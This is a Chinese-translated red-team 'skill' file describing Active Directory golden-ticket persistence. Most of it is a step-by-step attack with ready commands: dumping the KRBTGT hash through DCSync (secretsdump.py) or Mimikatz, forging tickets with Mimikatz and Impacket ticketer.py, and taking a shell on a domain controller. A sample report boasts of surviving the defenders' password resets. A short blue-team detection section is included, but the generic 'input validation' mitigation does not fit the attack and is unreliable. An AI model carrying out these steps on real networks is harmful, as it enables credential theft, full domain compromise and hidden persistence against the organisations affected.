---
name: active-directory-golden-ticket
title: Active Directory 持久化：黄金票据
description: 伪造高权限 Kerberos 票据授予票据（TGT），以在整个 Active Directory 域中获得持久、难以检测且长期的域管访问权限。在红队行动的最后阶段、已取得 Domain Admin 权限后使用本技能，模拟高级持续性威胁（APT）建立可抵御密码重置的深度持久化。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [active-directory, persistence, golden-ticket, krbtgt, mimikatz, impacket, kerberos, domain-admin, red-team]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/persistence/active-directory-golden-ticket/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Active Directory 持久化：黄金票据

## 使用场景
- 在完全攻陷 Active Directory 域（已取得 Domain Admin 权限）之后。
- 在长期红队行动中，为维持对网络的长期、隐蔽访问（持久化）。
- 用于模拟高端 APT 行为（例如 APT29/Cozy Bear、SolarWinds 事件）。
- 当你预见蓝队会发现你当前的访问权限并重置传统密码时。


## 前置条件
- 对目标 Windows/Linux 主机拥有管理员或 SYSTEM 级访问权限
- 理解目标的监控态势（Sysmon、EDR 覆盖范围）
- 已准备好待部署的 C2 框架 beacon 或 Payload
- 在建立持久化之前已记录清理流程

## 工作流程

### 阶段 1：获取 KRBTGT 哈希（王国之钥）

```bash
# 概念：在 Active Directory 中，KRBTGT 账号是一个被禁用的内置账号，
# 负责对所有 Kerberos TGT 票据进行数学签名与加密。
# 如果我们窃取该账号的 NTLM 哈希或 AES 密钥，理论上就可以签发自家的票据，
# 而域控会盲目地将其视为有效。

# 方法 1：通过网络执行 DCSync（动静最大，但最简单）
# 从拥有 Domain Admin 权限的机器上（通过 Impacket/Linux）
secretsdump.py CORP.LOCAL/AdminUser:Password@10.10.10.5 -just-dc-user krbtgt

# 方法 2：通过 Mimikatz 本地提取（需要对域控的 RDP/Shell）
mimikatz # privilege::debug
mimikatz # lsadump::lsa /inject /name:krbtgt

# 必须记录的结果：你务必安全记录以下内容：
# 1. 域名（例如 CORP.LOCAL）
# 2. 域 SID（例如 S-1-5-21-29177196-1896752002-3652875151）-> 去掉末尾的 -500
# 3. KRBTGT NTLM 哈希（例如 e0137ce52e935a82229dc47bc230f81d）
# 或者更好：KRBTGT AES256 密钥（隐蔽性高得多，EDR 更难发现）
```

### 阶段 2：伪造黄金票据（Windows / Mimikatz）

```bash
# 概念：现在我们离开域控。你可以去一台完全无特权的工作站，
# 甚至一台未加入域的机器从外部传入流量，然后伪造票据。

# 1. 在任意 Windows 端点上打开 Mimikatz
mimikatz # privilege::debug

# 2. 构造纯伪造的票据。注意：我们给自己分配 RID 500（内置 Administrator），
# 并赋予有效的 Active Directory 组 Domain Admins（512）。
mimikatz # kerberos::golden /user:FakeUser /domain:CORP.LOCAL /sid:S-1-5-21-29177196-1896752002-3652875151 /krbtgt:e0137ce52e935a82229dc47bc230f81d /id:500 /groups:512,513,518,519,520 /ptt

# 关于 OPSEC 的说明：传入 `/ptt` 会自动将伪造票据注入当前内存会话。
# 如果传入文件名（`/ticket:golden.kirbi`），则将其保存到磁盘以供后续使用。

# 3. 验证票据已在内存中
klist

# 4. 以不存在的 'FakeUser' 身份访问域控 C$ 盘
dir \\dc01.corp.local\C$
# 成功：实现完全的域统治。
```

### 阶段 3：伪造黄金票据（Linux / Impacket）

```bash
# 概念：从你的外部 Linux 攻击机伪造票据。

# 1. 使用 ticketer.py 构造黄金票据并保存为 .ccache 文件
ticketer.py -nthash e0137ce52e935a82229dc47bc230f81d -domain-sid S-1-5-21-29177196-1896752002-3652875151 -domain CORP.LOCAL FakeUser

# 2. 导出票据变量，以便 Impacket 工具使用
export KRB5CCNAME=/path/to/FakeUser.ccache

# 3. 在域控上获得高权限 shell
impacket-wmiexec -k -no-pass dc01.corp.local
```

### 阶段 4：利用持久化

```bash
# 为什么这如此危险？
# 1. 它独立于标准密码运作。如果蓝队意识到被入侵，
# 并强制对所有 Domain Admin 进行全局密码重置，你的票据依然有效。
# 2. 该票据是有效的。标准日志记录不会阻止它。
# 3. 默认情况下，MS 允许 TGT 存活 10 小时，但黄金票据可以被伪造为
# 轻松持续 10 年（Mimikatz 默认值）。

# 黄金票据 vs 白银票据：
# 黄金 = 由 KRBTGT 签名的伪造 TGT（可访问整个域）。
# 白银 = 由特定服务账号哈希签名的伪造 TGS（仅能访问该特定映射服务，例如 MSSQL/CIFS）。
```

## 🔵 蓝队检测与防御
- **黄金法则**：不惜一切代价保护 Domain Admin 凭据。攻击者若不先获得与 Domain Admin 对等的权限以转储 `krbtgt` 哈希，就无法执行黄金票据攻击。
- **双重 KRBTGT 密码重置**：在发现入侵后，使活动黄金票据失效的**唯一**方法是重置 `krbtgt` 账号密码**两次**（因为 AD 为复制目的保留 N-1 历史哈希）。有专门的 Microsoft 脚本可在不破坏活动会话的情况下安全完成此操作。
- **异常检测**：
  - 对签发寿命超过 10 小时（或你所在域默认值）的 Kerberos 票据告警。
  - 对分配给 Active Directory 中不存在的用户名（例如 "FakeUser"）的 Kerberos 票据告警。
  - 如果你的域严格强制 AES，则对使用 RC4（NTLM）而非 AES256 加密的 TGS 请求告警。这就是为什么攻击者在阶段 1 使用 AES256 密钥更隐蔽。
- **EDR 检测**：对 `secretsdump.py` 的行为模式告警（远程读取 SAM/SYSTEM/SECURITY 配置单元，随后发起 DRSUAPI RPC 调用 —— DCSync）。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| KRBTGT | 一个默认的 Active Directory 账号，用作加密 Kerberos 票据授予票据（TGT）的密钥服务 |
| DCSync | 一种冒充域控、向其他 DC 请求凭据复制（密码哈希）的技术 |
| TGT | 票据授予票据（Ticket Granting Ticket）；提供身份证明，允许用户请求访问其他服务的票据 |
| OPSEC | 行动安全（Operational Security）；以融入合法流量的方式伪造票据（例如避免硬编码 10 年寿命） |

## 输出格式
```
红队持久化行动报告
==================================
执行向量：T1558.001（黄金票据伪造）
已达成的前置条件：DA 攻陷；已在 DC02 上通过 DRSUAPI（DCSync）成功请求 KRBTGT AES256 密钥。

执行细节：
- 通过 Linux（ticketer.py）离线伪造黄金票据。
- 伪造参数：请求标准的 10 小时寿命，以规避长寿命 EDR 检测。用户名绑定到标准 Helpdesk 用户（j.smith），并嵌入 Domain Admin（RID 512）。
- 注入：票据已传入（PtT）至 Impacket 会话。

验证：
48 小时后验证持久化仍然有效。蓝队强制轮换了密码，但离线黄金票据有效绕过了密码校验，保持了对主域控不受限制的 WMI 访问。
```

## 🛡️ 修复与缓解策略
- **输入校验：** 清洗并严格对所有输入进行类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- AdSecurity：[Kerberos 黄金票据](https://adsecurity.org/?p=1515)
- MITRE ATT&CK：[黄金票据（T1558.001）](https://attack.mitre.org/techniques/T1558/001/)
- 冒充脚本：[Ticketer.py 文档](https://github.com/fortra/impacket/blob/master/examples/ticketer.py)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/red-teaming/persistence/active-directory-golden-ticket/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
